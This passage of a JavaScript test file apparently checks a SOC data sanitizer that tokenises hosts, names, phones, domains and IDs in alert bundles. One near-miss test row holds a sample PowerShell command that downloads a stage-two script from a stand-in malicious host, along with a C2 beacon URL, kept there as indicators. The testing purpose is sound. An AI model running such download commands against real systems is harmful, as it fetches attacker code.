  // A9. Hosts in a UNC path and in the customer's isolation exceptions (guard).
  { name: 'A9 guard: a host in a UNC path and the hosts of the customer\'s isolation exception list are HOST tokens',
    input: 'CommandLine: cmd /c copy \\\\FILESRV09\\deploy$\\install.wim C:\\temp\\\nCUSTOMER note: please isolate, exceptions: SRVAPP007, srvint002',
    gone: ['FILESRV09', 'SRVAPP007', 'srvint002'], keep: ['\\deploy$\\install.wim'] },
  // A10. Email signatures and mailbox subjects (guard).
  { name: 'A10 guard: a signature\'s first name, company, street, postal code and phone, and the company in a Subject, are tokens',
    input: 'Regards,\nDana\nExample Trading GmbH\n12 Sample Street, 10115 Berlin\nTel: +49 30 1234 5678\n\nSubject: Re: Invoice approval for Example Trading\nFolderItems: [{"Subject":"Payroll update - Example Trading GmbH"}]',
    gone: ['Dana', 'Example Trading', '12 Sample Street', '10115', '1234 5678'] },
  // A11. An Entra app registration's name: the organization in it is ORG once the paste names it (Naor, 24 Nov 2026, N4), guard.
  { name: 'A11 guard: an app registration named after the organization the header names: the organization is a token',
    input: 'Microsoft Defender | ExampleClinic\n# Graph via appreg-prd-exampleclinic-01\nAppDisplayName: appreg-prd-exampleclinic', gone: ['exampleclinic'] },
  // A12. The customer's name in a vendor asset link's path (defanged by the ticket, and plain): ORG, as elsewhere.
  { name: 'A12 the customer\'s name as a path segment of a defanged and of a plain link is its ORG token; the rest of the link stays',
    input: 'Customer: ExampleCorp Ltd\nLogo: hxxps://lp.vendor-example[.]net/Lv/ExampleCorp/logo.png\nhttps://lp.vendor-example.net/Lv/ExampleCorp/logo.png',
    gone: ['ExampleCorp'], keep: ['hxxps://lp.vendor-example[.]net/Lv/', '/logo.png'], must: [/^Customer: (ORG_\d+) Ltd\nLogo: hxxps:\/\/lp\.vendor-example\[\.\]net\/Lv\/\1\/logo\.png\nhttps:\/\/DOMAIN_\d+\/Lv\/\1\/logo\.png$/] },
  { name: 'A12 a Watch List term as a path segment of a defanged link is its token too',
    terms: 'ExampleCorp = ORG', input: 'hxxps://lp.vendor-example[.]net/Lv/ExampleCorp/logo.png', gone: ['ExampleCorp'], must: [/^hxxps:\/\/lp\.vendor-example\[\.\]net\/Lv\/ORG_\d+\/logo\.png$/] },
  { name: 'A12n near miss: a defanged indicator whose path holds no value of the case stays byte for byte',
    input: 'Customer: ExampleCorp Ltd\nhxxps://lp.vendor-example[.]net/Lv/Campaign/logo.png', keep: ['hxxps://lp.vendor-example[.]net/Lv/Campaign/logo.png'] },
  // A13. Group display names: the organization glued at the front of a group name is its token; no group word over-replaced.
  { name: 'A13 a group named after the organization the header names ("ExampleClinicDoctorsGrp"): the organization is its token, the group word stays; ViewersGrp stays',
    input: 'Microsoft Defender | ExampleClinic\nRoleOrGroup: ExampleClinicDoctorsGrp\nRoleOrGroup: ViewersGrp\n"RoleOrGroup":"ExampleClinicNursesGrp"',
    gone: ['ExampleClinic'], keep: ['DoctorsGrp\n', 'RoleOrGroup: ViewersGrp', 'NursesGrp"'], mustNot: [/SECRET_/], must: [/^Microsoft Defender \| (ORG_\d+)\nRoleOrGroup: \1DoctorsGrp\nRoleOrGroup: ViewersGrp\n"RoleOrGroup":"\1NursesGrp"$/], roundTrip: true },
  { name: 'A13n near miss: a group word that only starts like the organization stays ("ExampleClinical" beside ExampleClinic)',
    input: 'Microsoft Defender | ExampleClinic\nRoleOrGroup: ExampleClinicalTrialsGrp', keep: ['ExampleClinicalTrialsGrp'] },
  // A14. Coordinates in a link's LL= parameter.
  { name: 'A14 coordinates in a link\'s LL= (and ll=, latlng=) parameter are one GEO token per pair; the rest of the link stays',
    input: 'https://maps.example-maps.com/?LL=12.34567%2C56.78901&z=12\nhttps://maps.example-maps.com/?ll=-12.3456,56.7890\nhttps://maps.example-maps.com/place?latlng=12.34567%2C-56.78901',
    gone: ['12.34567', '56.78901', '12.3456', '56.7890'], keep: ['?LL=', '&z=12', '?ll=', '?latlng='], must: [/\?LL=GEO_\d+&z=12\n/], roundTrip: true },
  { name: 'A14n near miss: a version or a zoom in a query stays',
    input: 'https://example.test/app?v=1.2345&z=12.5\nhttps://example.test/app?ll=1.2', exact: true },
  // A15. An alert-name word and a Windows path version (guards).
  { name: 'A15 guard: an alert name in an analyst note and the PowerShell path version stay as written',
    input: 'Analyst note: Unusual Graph API call from a new country\nAlert: Unusual Azure API call\nINDICATORS: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\npath: c:\\windows\\syswow64\\windowspowershell\\v1.0\\powershell.exe', exact: true },
  // A16. An alert's Entities JSON stays whole JSON (guard).
  { name: 'A16 guard: an ALERT Entities line stays valid JSON with every entity whole',
    input: 'ALERT Entities: [{"$id":"9","SessionId":"11111111-aaaa-4bbb-8ccc-999999999999","Roles":["Attacker"],"Type":"cloud-logon-session"},{"$id":"10","Address":"203.0.113.45","Type":"ip"},{"$id":"11","Name":"jdoe","UPNSuffix":"example.test","Roles":["Victim"],"Type":"account"}]',
    keep: ['"Roles":["Attacker"],"Type":"cloud-logon-session"}', '"Address":"203.0.113.45","Type":"ip"}', '"Roles":["Victim"],"Type":"account"}]'],
    check: out => { try { JSON.parse(out.replace(/^ALERT Entities: /, '')); return ''; } catch (e) { return 'INVALID JSON'; } } },
  // Z. The raw-bundle marker (a brief of 27 Nov 2026): the first line of a raw bundle,
  //    dropped from the sanitized output; anywhere else ordinary text. Made-up bundles.
  { name: 'Z1 a bundle whose first line is the RAW marker: the marker line is gone, the bundle header and the rest come out as without it',
    input: '=== RAW BUNDLE: paste into the Data Sanitizer first ===\n=== ZENDESK ALERT BUNDLE v1 · Bundle: cfc-ab12cd ===\nTicket #123456\nUser: jdoe@contoso.example',
    gone: ['RAW BUNDLE', 'jdoe'], must: [/^=== ZENDESK ALERT BUNDLE v1 · Bundle: \S+ ===\nTicket #123456\nUser: USER_\d+$/], roundTrip: false },
  { name: 'Z1 with \\r\\n line ends and trailing spaces after the marker: the marker line and its line end are gone, the other line ends stay',
    input: '=== RAW BUNDLE: paste into the Data Sanitizer first ===  \r\n=== ZENDESK ALERT BUNDLE v1 · Bundle: cfc-ab12cd ===\r\nTicket #123456\r\n',
    gone: ['RAW BUNDLE'], must: [/^=== ZENDESK ALERT BUNDLE v1 · Bundle: \S+ ===\r\nTicket #123456\r\n$/] },
  { name: 'Z1 the marker first after empty lines, and with no bundle header after it: still dropped (the empty lines stay)',
    input: '\n\n=== RAW BUNDLE: paste into the Data Sanitizer first ===\nNote: the customer confirmed.', must: [/^\n\nNote: the customer confirmed\.$/] },
  { name: 'Z1n near misses: a bundle with no marker is unchanged; the marker in the middle of a note, or not alone on its line, stays as written',
    input: '=== ZENDESK ALERT BUNDLE v1 · Bundle: abc ===\nNote: the bundle began with === RAW BUNDLE: paste into the Data Sanitizer first ===\nQuote:\n=== RAW BUNDLE: paste into the Data Sanitizer first ===\nend', exact: true },
  { name: 'Z1n near miss: a first line that only resembles the marker stays',
    input: '=== RAW BUNDLE: paste into the Data Sanitizer first === (copied)\nNote', exact: true },
  // A17. A sender IP is never replaced with another IP (guard).
  { name: 'A17 guard: a SenderIPs list and a SenderIPv4 keep their public IPs, never 255.255.255.255',
    input: 'SenderIPs\tSubject\n["203.0.113.45"]\tHello\n{"SenderIPs":["203.0.113.45","198.51.100.7"],"SenderIPv4":"203.0.113.45"}', exact: true },
];
// The request of 26 Nov 2026, the list LOOP_1126 (1.15.13). Items 2 (query code), 3 (the bundle code) and 5 (the gaps); item 4 is Restore's (tests/reply.test.js
// already counts); item 1 is the next update's. Every value is invented. "L<item>" in the names; "n" a near miss; "guard" a row that did not
// reproduce on 1.15.12.
const LOOP_1126 = [
  // Item 3. A bundle code after "Bundle:" stays readable, also when an earlier case saved it as a host.
  { name: 'L3 a bundle code after "Bundle:" stays as written (it was HOST)',
    input: '=== ZENDESK ALERT BUNDLE v1 · Bundle: cfc-ab12cd ===\nTicket: #123456 · Masquerading\nHost: WS-FIN-07', keep: ['=== ZENDESK ALERT BUNDLE v1 · Bundle: cfc-ab12cd ===\nTicket: #123456'], gone: ['WS-FIN-07'] },
  { name: 'L3 the bundle code stays when a case saved by an older version holds it as a host',
    poison: [['cfc-ab12cd', 'HOST']], input: '=== ZENDESK ALERT BUNDLE v1 · Bundle: cfc-ab12cd ===', exact: true },
  { name: 'L3n near miss: a host named like a code, with no "Bundle:" before it, is still a host',
    input: 'Hostname: cfc-ab12cd\nBundle: cfc-ab12cd', gone: ['Hostname: cfc-ab12cd'], keep: ['Bundle: cfc-ab12cd'] },
  // Item 4. Restore in the same case gives every token its value back and changes nothing else: headings, the bundle line, ticket numbers,
  // check marks, a double space, an indent; an unknown token stays (the page's toast counts and lists them, tests/reply.test.js).
  { name: 'L4 Restore of a close in the case that sanitized the bundle: every token its value, nothing else changed, an unknown token kept',
    input: '=== ZENDESK ALERT BUNDLE v1 · Bundle: cfc-ab12cd ===\nHost: WS-FIN-07\nUser: CONTOSO\\jdoe\nIP: 10.1.2.3', // allow-real-looking
    restoreProbe: '=== CLOSE · Bundle: cfc-ab12cd ===\n2.3 Attempted  Actions\n☑ Isolated HOST_01 ✓\n⚠ DOMAIN_01\\USER_01 password reset · #123456\n[x] Duplicate of #123401\n   - IP_INT_01 blocked\nHOST_99 is not in this case\n',
    restoreExpect: '=== CLOSE · Bundle: cfc-ab12cd ===\n2.3 Attempted  Actions\n☑ Isolated WS-FIN-07 ✓\n⚠ CONTOSO\\jdoe password reset · #123456\n[x] Duplicate of #123401\n   - 10.1.2.3 blocked\nHOST_99 is not in this case\n', restoreExact: true }, // allow-real-looking
  // Item 2. A device class GUID in a query stays (a public constant); the values of the query are still tokens.
  { name: 'L2 a device class GUID in a hunting query stays as written; the host and the user in the query are tokens',
    input: 'dataset = xdr_data\n| filter agent_hostname = "WS-FIN-07"\n| filter action_device_class_guid = "36fc9e60-c465-11cf-8056-444553540000"\n| filter actor_effective_username = "CONTOSO\\\\jdoe"\nClassGuid: {36fc9e60-c465-11cf-8056-444553540000}',
    keep: ['action_device_class_guid = "36fc9e60-c465-11cf-8056-444553540000"', 'ClassGuid: {36fc9e60-c465-11cf-8056-444553540000}'], gone: ['WS-FIN-07', 'jdoe'] },
  { name: 'L2n near miss: a GUID under another key in the same query is still a token',
    input: '| filter action_device_class_guid = "36fc9e60-c465-11cf-8056-444553540000"\n| filter agent_id = "11111111-2222-3333-4444-555555555555"', gone: ['11111111-2222-3333-4444-555555555555'] },
  // Item 5, leaks first.
  { name: 'L5 the isolation contacts\' bare ten-digit mobiles (050 to 059) are PHONE tokens; a landline only on a line that says phone or hot line',
    input: '2. Phone numbers for immediate update:\nContoso Emergency HOT Line: 0541234567\nDana Levi (Primary) : 0521234567\nOmer Katz (Secondary): 0531234567\nIsolation contact: Dana, 0541234567\nOffice hot line 031234567',
    gone: ['0541234567', '0521234567', '0531234567', '031234567'], must: [/HOT Line: (PHONE_\d+)\n[\s\S]*Isolation contact: NAME_\d+, \1\n/] },
  { name: 'L5n near misses: a ten-digit rule id, a nine-digit number with no phone word, a mobile inside a longer number or a link stay',
    input: 'Masquerading - 4203898100\nReference 039337424\nOrder 105412345678\nhttps://example.test/a/0541234567', exact: true },
  { name: 'L5 a first name in quotes after a verb of contact is a NAME token (call "Dana", also contact "Yossi")',
    input: 'IMPORTANT: call "Dana" before isolating\nClient has IR service, for major incidents also contact "Yossi"\nPlease inform “Noa Levi” first',
    gone: ['Dana', 'Yossi', 'Noa', 'Levi'], must: [/call "NAME_\d+" before/, /contact "NAME_\d+"\n/] },
  { name: 'L5n near misses: a product, a team or an everyday word in quotes after a verb of contact stays',
    input: 'call "Microsoft" support\ncontact "IT Helpdesk"\nplease email "Security" team\nask "Admin" for access', exact: true },
  { name: 'L5 an address with an HTML-encoded "&" in its local part (soc&amp;ops@…) is one USER token, nothing of it readable',
    input: '1. Group email (used for all communications): soc&amp;ops@contoso.example\n2. Customer email: it&amp;sec@contoso.example',
    gone: ['soc&amp;', 'it&amp;', 'ops@', 'sec@'], must: [/communications\): USER_\d+\n2\. Customer email: USER_\d+$/], roundTrip: true },
  { name: 'L5 CrowdStrike\'s agent id written with a space (aid <32 hex>) is a GUID token, the same as after "Agent ID:"',
    input: 'Detection: aid 4f1c2e3d4b5a69788796a5b4c3d2e1f0, Login domain EXAMPLECORP\nAgent ID: 4f1c2e3d4b5a69788796a5b4c3d2e1f0', // allow-real-looking
    gone: ['4f1c2e3d4b5a69788796a5b4c3d2e1f0', 'EXAMPLECORP'], must: [/aid (GUID_\d+), Login domain DOMAIN_\d+\nAgent ID: \1$/] }, // allow-real-looking
  { name: 'L5 an IPv4 address glued to words (from10.1.2.3to) is a token with one space before it; an external one stays (IOC); a version stays', // allow-real-looking
    input: 'Connection from10.1.2.3to the server\nConnection from203.0.113.7to the server\nversion 10.0.19041.1 and v1.2.3.4', // allow-real-looking
    gone: ['10.1.2.3'], keep: ['from203.0.113.7to', 'version 10.0.19041.1 and v1.2.3.4'], must: [/^Connection from IP_INT_\d+to the server\n/], mustNot: [/HOST_/] }, // allow-real-looking
  { name: 'L5 an organization of the case as a whole folder or file of a path, in any letter case, is its ORG token; a program\'s own folder stays',
    input: 'Customer: Contoso Ltd\nPath: c:\\program files\\contoso\\agent.exe\n/opt/contoso/bin/run.sh\nC:\\Users\\Public\\Documents\\Contoso.xlsx\nc:\\program files\\examplevendor\\agent.exe',
    gone: ['contoso', 'Contoso'], keep: ['c:\\program files\\', '\\agent.exe', '/bin/run.sh', '.xlsx', 'c:\\program files\\examplevendor\\agent.exe'] },   // Restore gives the organization's own spelling (one key per value in lower case)
  // The independent review of 1.15.13 (27 Nov 2026); "r" in their names.
  { name: 'L5r (review) every landline on a phone line is PHONE, also in Hebrew; an ID, a stack frame or a queue number on such a line stays',
    input: 'Phone: 031234567, 041234567, 081234567\nTel 021234567; Tel 091234567\nטלפון 041234568\nContact Dana, landline 031234568, ID 041234569\nCall stack: frame 041234570\nContact center queue 031234570',
    gone: ['031234567', '041234567', '081234567', '021234567', '091234567', '041234568', '031234568'], keep: ['ID 041234569', 'frame 041234570', 'queue 031234570'] },
  { name: 'L5r (review) a mobile after "=", in a link, or after an id\'s label stays; one right after a colon or in a list with "/" is PHONE',
    input: 'https://example.test/?id=0541234567&x=1\nProcessId=0541234567\nEventRecordID 0541234567\nID: 0541234567\nHot Line:0521234567 Dana:0531234567 phone: 0551234567/0561234567',
    keep: ['?id=0541234567&x=1\nProcessId=0541234567\nEventRecordID 0541234567\nID: 0541234567'], gone: ['0521234567', '0531234567', '0551234567', '0561234567'] },
  { name: 'L5r (review) a glued address only in prose: never inside a link, an address, a path or a version, nor with a fourth octet that runs on',
    input: 'http://srv10.1.2.3/path jdoe@host10.1.2.3 C:\\logs\\run10.1.2.3.txt setup10.1.2.3.exe v10.1.2.3 KB10.1.2.3 x10.1.2.300 id10.1.2.256', exact: true }, // allow-real-looking
  { name: 'L3r (review) a bundle code glued to a domain or an address is not shielded',
    input: 'Bundle: cfc-ab12cd.contoso.local and srv01.contoso.local\nBundle: cfc-ab12cd@contoso.example', gone: ['contoso.local', 'cfc-ab12cd@'] },
  { name: 'L5r (review) "Login domain" before a built-in name (IIS APPPOOL, WORKGROUP, BUILTIN) or a two-letter word stays',
    input: 'Login domain IIS APPPOOL; Login domain WORKGROUP; Login domain BUILTIN; Login domain AB', exact: true },
  { name: 'L5r (review) a product, a place or a team in quotes is no person; a second quoted name is one; a person of the case keeps one token',
    input: 'User: Dana Cohen\nask "Claude" or "Alexa"\ncontact "Dell" or "Victor Ops"\ncontact "Paris"\nIMPORTANT: call "Dana" and "Yossi" first',
    keep: ['ask "Claude" or "Alexa"', 'contact "Dell" or "Victor Ops"'], gone: ['Dana', 'Yossi', 'Paris'], must: [/^User: (NAME_\d+)\n[\s\S]*call "\1" and "NAME_\d+" first$/] },
  { name: 'L5r (review) French and VB compiler codes stay; a CS postal box before a colon is still an address',
    input: 'erreur CS0103 : nom inconnu\nerror BC30451: x is not declared\nSociété Contoso, CS 4567: 33000 Bordeaux', keep: ['erreur CS0103 : nom inconnu', 'error BC30451: x is not declared'], gone: ['CS 4567', 'Bordeaux'] },
  { name: 'L2r (review) a GUID under a key that only ends in "ClassGuid" (MyClassGuid) is still a token',
    input: 'MyClassGuid: 11111111-2222-3333-4444-555555555555', gone: ['11111111-2222-3333-4444-555555555555'] },
  { name: 'L5r (review) an organization named like a program folder (Desktop, Python) leaves that folder; a folder joining its words is its own ORG token, restoring exactly',
    input: 'Customer: Desktop Ltd\nC:\\Users\\Public\\Desktop\\a.txt\nCustomer: Python Ltd\nC:\\Python\\python.exe\nCompany: Northwind Traders Ltd\n/opt/northwindtraders/run',
    keep: ['\\Desktop\\a.txt', 'C:\\Python\\python.exe'], gone: ['northwindtraders'], roundTrip: true },
  { name: 'L5r (review) an address with a plain "&" in its local part is one USER token too',
    input: 'soc&ops@contoso.example', gone: ['soc&', 'ops@'], roundTrip: true },
  { name: 'L5r (review 2) a landline after another label on a phone line, a caller id, a Hebrew word with a prefix or a plural, "Phones" and "PhoneNumber" are PHONE',
    input: 'Phone: 031234567 | Office: 041234567\nCaller ID: 0541234567 CallerId=0521234567\nבטלפון 031234568\nטלפונים 031234569\nPhones: 041234568 / 041234569\nPhoneNumber 081234567',
    gone: ['031234567', '041234567', '0541234567', '0521234567', '031234568', '031234569', '041234568', '041234569', '081234567'] },
  { name: 'L5r (review 2) an ID after ת.ז. or "ID:" on a phone line is no phone (an ID label vouches for an ID), and ניידות and טלפוני stay',
    input: 'Phone: 031234567 | ID: 041234567\nטלפון 031234568 ת.ז. 041234568\nניידות 031234569\nטלפוני 031234570', keep: ['ID: 041234567', 'ניידות 031234569', 'טלפוני 031234570'], gone: ['031234567', '031234568'], must: [/ת\.ז\. SSN_\d+/] },
  { name: 'L5r (review 2) a glued address before a full stop or a port is IP; one before a file extension stays',
    input: 'Traffic from10.1.2.3. Then IP10.1.2.4:445 opened. File run10.1.2.5.txt', gone: ['10.1.2.3', '10.1.2.4'], keep: ['run10.1.2.5.txt'] }, // allow-real-looking
  { name: 'L5r (review 3) a quoted first name that takes the person\'s token adds no key: a word, an account and a path keep theirs',
    pre: ['User: Rose Cohen\nplease call "Rose"'], input: 'CPU usage rose to 90%', exact: true },
  { name: 'L5r (review 3) ...and a later account of that first name keeps a USER token',
    pre: ['User: Dana Cohen\nplease call "Dana"'], input: 'UserName: dana\nC:\\Users\\dana\\x', must: [/^UserName: (USER_\d+)\nC:\\Users\\\1\\x$/] },
  { name: 'L5r (review 3) a quoted name with no person in the case is swept capitalised, never as a word in lower case',
    input: 'please contact "Grace"\nGrace said ok; the grace period is 30 days', keep: ['the grace period'], gone: ['Grace said'], roundTrip: true },
  { name: 'L5r (review 3) a Contact ID or a Cell ID is a record\'s number, no phone',
    input: 'Contact ID: 0541234567\nCell ID 0521234567', exact: true },
  // Item 5, over-replacement.
  { name: 'L5 a compiler\'s error code (error CS0103:, warning MSB3277) is no address and no host',
    input: 'Remove-AppxPackage $pkg; error CS0103: The name x does not exist\nwarning MSB3277 found conflicts', exact: true },
  { name: 'L5n near miss: a French CEDEX line\'s CS code is still an address',
    input: 'CS 12345 - 75000 Paris Cedex 15', gone: ['12345', '75000', 'Paris'] },
  // Item 5, guards (not reproduced on 1.15.12 with the request's shapes).
  { name: 'L5 guard: a closing reason in a history row, a public signer, PowerShell cmdlets and variables, timestamps stay as written',
    input: '#123401 · Customer Approved · 12 Nov\n#123404 · Closed - Customer Approved · 14 Nov\nSigner: Microsoft Corporation\nSigned by: Google LLC\nGet-ChildItem $env:TEMP | Remove-Item -Force\n2026-11-25 08:10:44.123 UTC process started\n2026-11-25T08:10:44.123Z child', exact: true },
  { name: 'L5 guard: display names in TargetResources JSON and in a CSV\'s JSON column, a PUID, a username in an account entity, a host in two letter cases',
    input: 'TargetResources: [{"displayName":"Dana Levi","type":"User"}]\nTimeGenerated,TargetResources\n2026-11-25T08:10:44Z,"[{""displayName"":""Omer Katz""}]"\nPUID: 1003200012345678\n{"Type":"account","Name":"dlevi","NTDomain":"CONTOSO"}\nHostname: WS-EXAMPLE01\nhost=ws-example01',
    gone: ['Dana', 'Levi', 'Omer', 'Katz', '1003200012345678', 'dlevi', 'WS-EXAMPLE01', 'ws-example01'], must: [/Hostname: (HOST_\d+)\nhost=\1$/] },
  { name: 'L5 guard: one CID twice is one token; a pm_ tag\'s person is a token, other tags stay; an agent\'s name keeps one token across lines; a requester team named after the organization',
    input: 'Customer ID (CID): 0a1b2c3d4e5f60718293a4b5c6d7e8f9\ncid=0a1b2c3d4e5f60718293a4b5c6d7e8f9\nTags: pm_omer_katz, cortex_xdr, mte_alert\nAssignee: ACME MDR - SOC - Avi Cohen\n#123401 · Avi Cohen · 12 Nov\nRequester: ExampleCorp Security Team', // allow-real-looking
    gone: ['omer_katz', 'Avi', 'Cohen', 'ExampleCorp'], keep: ['cortex_xdr, mte_alert', ' Security Team'], must: [/\(CID\): (GUID_\d+)\ncid=\1\n/, /SOC - (NAME_\d+)\n#123401 · \1 · 12 Nov/] },
];
// The SOC audit's brief of 30 Nov 2026 on the customer's own domains (1.15.17, the list OWN_1130: "OD" the brief's items, "r" the
// independent review). Every value is invented.
const OWN_1130_BUNDLE = '=== CUSTOMER ===\nOwn domains: examplecorp.example, examplecorp.co.il, examplecorp-asia.com\n=== THIS TICKET ===\n' +
  'Helper Link: http://soctool9.net.socexample.com:5550/ListEdit.aspx?resourceid=Ab12Cd34\nBlink Execution URL: https://x1234.eu1.blinkops.com/runs/5678\n' +
  '=== ALERT ===\nUser: jane@examplecorp.example\nSender: news@vendor-mail.example\nMail from examplecorp.co.il and https://portal.examplecorp-asia.com/x';
const OWN_1130 = [
  { name: 'OD1 External domains off: no own domain, customer address domain or SOC tool host stays; the sender\'s domain stays readable', opts: { optExtDomain: false },
    input: OWN_1130_BUNDLE, gone: ['examplecorp', 'socexample', 'soctool9', 'blinkops', 'x1234', 'jane'],
    keep: ['@vendor-mail.example', ':5550/ListEdit.aspx?resourceid=', '/runs/5678', '=== CUSTOMER ===', 'Own domains: '],
    must: [/^Own domains: DOMAIN_01, DOMAIN_02, DOMAIN_03$/m, /^Helper Link: http:\/\/DOMAIN_\d+:5550\//m, /^Blink Execution URL: https:\/\/DOMAIN_\d+\/runs\/5678$/m, /^Mail from DOMAIN_02 and /m] },
  { name: 'OD2 FQDN off: the own domains are tokens, the same token in prose and in a link', opts: { optFqdn: false },
    input: OWN_1130_BUNDLE, gone: ['examplecorp', 'socexample', 'blinkops'], must: [/^Own domains: DOMAIN_01, DOMAIN_02, DOMAIN_03$/m, /^Mail from DOMAIN_02 and https:\/\/portal\.DOMAIN_03\/x$/m] },
  { name: 'OD3 both off: the own domains and the address domain are still tokens', opts: { optExtDomain: false, optFqdn: false },
    input: OWN_1130_BUNDLE, gone: ['examplecorp', 'socexample', 'blinkops'], keep: ['@vendor-mail.example'] },
  { name: 'OD4 a list of .test names: every item, the first one too, with External domains off', opts: { optExtDomain: false },
    input: 'Own domains: example-corp.test, example-corp2.test, other-corp.test\nContact: admin@example-corp.test',
    gone: ['example-corp', 'other-corp'], must: [/^Own domains: DOMAIN_01, DOMAIN_02, DOMAIN_03$/m] },
  { name: 'OD4b the same on default settings',
    input: 'Own domains: example-corp.test, example-corp2.test, other-corp.test', gone: ['example-corp', 'other-corp'], must: [/^Own domains: DOMAIN_01, DOMAIN_02, DOMAIN_03$/] },
  { name: 'OD5 a later paste of the case: the own domain in an address stays a token with External domains off', opts: { optExtDomain: false },
    pre: ['Own domains: examplecorp.example'], input: 'From: billing@examplecorp.example\nSender: news@vendor-mail.example', gone: ['examplecorp'], keep: ['@vendor-mail.example'] },
  { name: 'OD6 near misses: no domain on the list, a link after another label, a bare "Domains:" line stay as before', opts: { optExtDomain: false },
    input: 'Own domains: none listed\nReference URL: https://docs.vendor-example.com/kb/42\nDomains: phish-example.com', exact: true },
  { name: 'OD7 Restore gives every own domain and tool host back as written', opts: { optExtDomain: false }, input: OWN_1130_BUNDLE.replace('?resourceid=Ab12Cd34', ''), roundTrip: true },
  // The independent review of 1.15.17.
  { name: 'OD r1 FQDN off, a later paste: an own domain inside a dotted name and a link is still its token', opts: { optExtDomain: false, optFqdn: false },
    pre: ['Own domains: examplecorp.example, examplecorp-asia.com'], input: 'Host dc01.examplecorp-asia.com\nLink https://portal.examplecorp.example:8443/x?y=1',
    gone: ['examplecorp'], keep: [':8443/x?y=1'], must: [/^Host dc01\.DOMAIN_\d+\nLink https:\/\/portal\.DOMAIN_\d+:8443\/x\?y=1$/] },
  { name: 'OD r2 the list after a bullet, in bold, with a count, as a table row, one a line under the label', opts: { optExtDomain: false },
    input: '- Own domains: examplecorp.example\n**Own domains:** examplecorp-asia.com\nOwn domains (2): examplecorp.net, examplecorp.org\n| Customer domains | examplecorp.info |\nOwn domains:\n- examplecorp.biz\nNext: field\nSee examplecorp.example, examplecorp-asia.com, examplecorp.net, examplecorp.org, examplecorp.info and examplecorp.biz',
    gone: ['examplecorp'], keep: ['Next: field'] },
  { name: 'OD r2b a tool link in angle brackets, with a note, as a Markdown link', opts: { optExtDomain: false },
    input: 'Helper Link: <http://soctool9.net.socexample.com:5550/a>\nHelper link (internal): https://soctool8.socexample.com/b\n- Helper Link: [open](http://soctool6.socexample.com/c)',
    gone: ['socexample', 'soctool'], keep: [':5550/a>', '/b\n', '[open](http://', '/c)'] },
  { name: 'OD r3 near miss: an execution link of an alert is an indicator, not the SOC\'s tool', opts: { optExtDomain: false },
    input: 'Payload Execution URL: http://malicious-example.net/stage2.ps1\nRemote execution url: https://c2-example.org:8443/beacon?id=7\nCommand: iwr http://malicious-example.net/stage2.ps1', exact: true },
  { name: 'OD r4 near misses: a line with file names or prose is no list; "Client domain:" is a log field', opts: { optExtDomain: false },
    input: 'Own domains: examplecorp.example, report.pdf, setup.exe\nCustomer domains: examplecorp.example (phish-example.com is the lookalike)\nClient domains: n/a - sender was phish-example.com\nClient domain: malicious-example.net\nIOC: phish-example.com',
    keep: ['report.pdf, setup.exe', '(phish-example.com is the lookalike)', 'sender was phish-example.com', 'Client domain: malicious-example.net', 'IOC: phish-example.com'] },
  { name: 'OD r5 near miss: a longer name that starts or ends with an own domain is another domain, never half a token',
    input: 'Own domains: examplecorp.example, examplecorp.co\nIOC: examplecorp.example-verify.example.net\nSee examplecorp.co.il', mustNot: [/DOMAIN_\d+-verify/, /DOMAIN_\d+\.il/] },
  { name: 'OD r7 one a line: the block ends where the indent or the bullet changes (an indicator under the list stays)', opts: { optExtDomain: false },
    input: 'Own domains:\n  examplecorp.example\n  examplecorp-asia.com\nphish-example.com\n\nIOC: phish-example.com', gone: ['examplecorp'], keep: ['\nphish-example.com\n', 'IOC: phish-example.com'] },
  { name: 'OD r8 a wildcard item, "and" between items, a tool link with no scheme', opts: { optExtDomain: false },
    input: 'Own domains: *.examplecorp.example, examplecorp-asia.com\nCustomer domains: examplecorp.net and examplecorp.org\nHelper Link: soctool5.socexample.com/c\nSee examplecorp-asia.com, examplecorp.net and examplecorp.org; mail jane@examplecorp.example',
    gone: ['examplecorp', 'socexample', 'jane'], keep: ['Own domains: *.DOMAIN_', '/c\n'] },
  { name: 'OD r6 a NetBIOS name and the listed domain keep one token',
    input: 'Own domains: examplecorp.example\nAccount: EXAMPLECORP\\jdoe\nUPNSuffix: examplecorp.example', must: [/^Own domains: (DOMAIN_\d+)\nAccount: \1\\USER_\d+\nUPNSuffix: \1$/] },
];
// The SOC audit's gap list of 30 Nov 2026 (1.15.18, the list GAPS_1130: "G" and the brief's item, "n" a near miss, "guard" a shape that
// already passes, "r" the independent review). Every value is invented.
const GAPS_1130 = [
  { name: 'G1 guard: recipients on a To: line with real-looking surnames are names (the brief\'s "Example" and "Sample" are words the engine never takes for a surname)',
    input: 'To: ORG_01 - Jane Levinson, ORG_01 - John Harrow', gone: ['Jane', 'Levinson', 'John', 'Harrow'], keep: ['To: ORG_01 - '] },
  { name: 'G2 a first name glued to the team code in an agent display name joins the person\'s token',
    input: 'Assignee: Example MDR - SOC-Dana Levinson', gone: ['Dana', 'Levinson'], must: [/^Assignee: ORG_\d+ MDR - SOC-(NAME_\d+)$/] },
  { name: 'G2 Restore gives the agent label back', input: 'Assignee: Example MDR - SOC-Dana Levinson', roundTrip: true },
  { name: 'G3 a login after "Attached by" in a ServiceNow attachment header', input: 'Attached by jexample On 2026-01-05 10:12:00',
    gone: ['jexample'], must: [/^Attached by USER_\d+ On 2026-01-05 10:12:00$/] },
  { name: 'G3n near miss: a sentence that starts with "Attached by" stays', input: 'Attached by the customer on request.', exact: true },
  { name: 'G4 an internal name with escaped dots inside a regular expression: one token, linked to the plain name\'s, Restore gives it back as written',
    input: 'python -c "re.match(r\'app\\.corp\\.example\\.test\', s)"\nhost app.corp.example.test', gone: ['app\\.corp', 'app.corp'], must: [/re\.match\(r'DOMAIN_\d+', s\)/], roundTrip: true },
  { name: 'G4n near miss: escaped dots of code stay (os\\.path\\.join, a public site)', input: 'grep -E "os\\.path\\.join|www\\.google\\.com" app.py', exact: true },
  { name: 'G6 a method call is no domain', input: 'print(Path.home())\nx = Path.cwd() / "data"', exact: true },
  { name: 'G6n near miss: a domain before a bracket is still a domain', input: 'Contacted srv01.corp.local (192.0.2.15)', gone: ['srv01', 'corp.local'] },
  { name: 'G7 a program\'s folder with its version is no host', input: 'C:\\Users\\jdoe\\AppData\\Local\\Programs\\Python\\Python311\\python.exe',
    gone: ['jdoe'], keep: ['\\Programs\\Python\\Python311\\python.exe'] },
  { name: 'G7n near miss: an asset-tag host is still a host', input: 'Host WEBSRV0042 reached ABCD0123', gone: ['WEBSRV0042', 'ABCD0123'] },
